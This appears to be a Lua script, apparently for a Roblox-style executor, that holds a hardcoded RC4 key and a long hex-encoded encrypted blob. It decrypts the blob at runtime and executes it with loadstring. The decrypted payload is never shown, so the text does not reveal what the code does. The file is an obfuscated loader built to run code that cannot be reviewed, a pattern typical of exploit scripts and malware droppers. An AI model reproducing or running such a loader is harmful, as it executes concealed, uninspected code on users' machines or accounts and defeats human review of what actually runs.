--[[ ⚓ El Capitan on top ]]
local k="fa36710d455ffdaa1319aed8f6ede64b9cd39e7daf2c5ec05e5f05a65a8701f4"
local d="21a973e4bfc0cc99444d10df07cb87b1f4321f9d874c625d1c7820b18b35394d6fe13e29a0b9cd8931beb54c3b339b4766c6a83a48bfda54113d973fb606b18903422eead35226020e5d309a94de30192ce494a4cb3ce901b2814b8f2cf19c81e6ab7cb91f2b95ad19851917c9b53171615b39a69a77adae98f0f38b0ac729f78a2ee03e834b06e18838e423bd0457263f02ef6163b2ec8bb8e7c310ff6b28eb88cd91d2a9b23bd82677dc2658fc707f36be179f1b0016772072d57e9c5b98a0d141795b54090acaacb6f7f39f57e2e0a16cae758b9bc05da041fa2a9029ffc0e84db33941958edafb7c391adefbf5daf915e8128b68d9463a1d4641fe43f5e0e1068e631812e20e3dc12058fc44f431a2c912d21b877d7ac4d1f274f8ee18d0131a0eeb58f7328f54e47533cf190089bce97d0bc568e75b1b7bf1e66234b691b015063c6b8d2ec60cfe2bf65dda7b0c18d3be04d64de1bd1b32c0efdc66ded7b248f1eb0f48edeaa434b9b459eb1fc010901ce01afaee2eb6aa04774ef0e420d8ebf482234a62ffecfc549d0ec08c2881887c790817e9cc5ecd16c6f747c7f9fe416d2da31a18582d39eb8a5e5877a388da053ad3b1703b60c70aff1f5b43d7a4137ae7a338e8348805c11d1ce64d1a77865a6616aa995e0ca9519db3fc37b3472fe232ac2c164ab79ba9e447d9bbfbd42f0237b74734f6d8517b48f895780bf4b8d2bbf12d7770e9bb31ff6f9830fe27a9a6db11f8b651a048daa3f6769183c970f5d5bb5422ffc880182a8e0090545f56ee8ac9413aa03dfafe9f77d30e2389f8f6e1ad8731da8583caf9d37f7c592d6d0c0321864f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
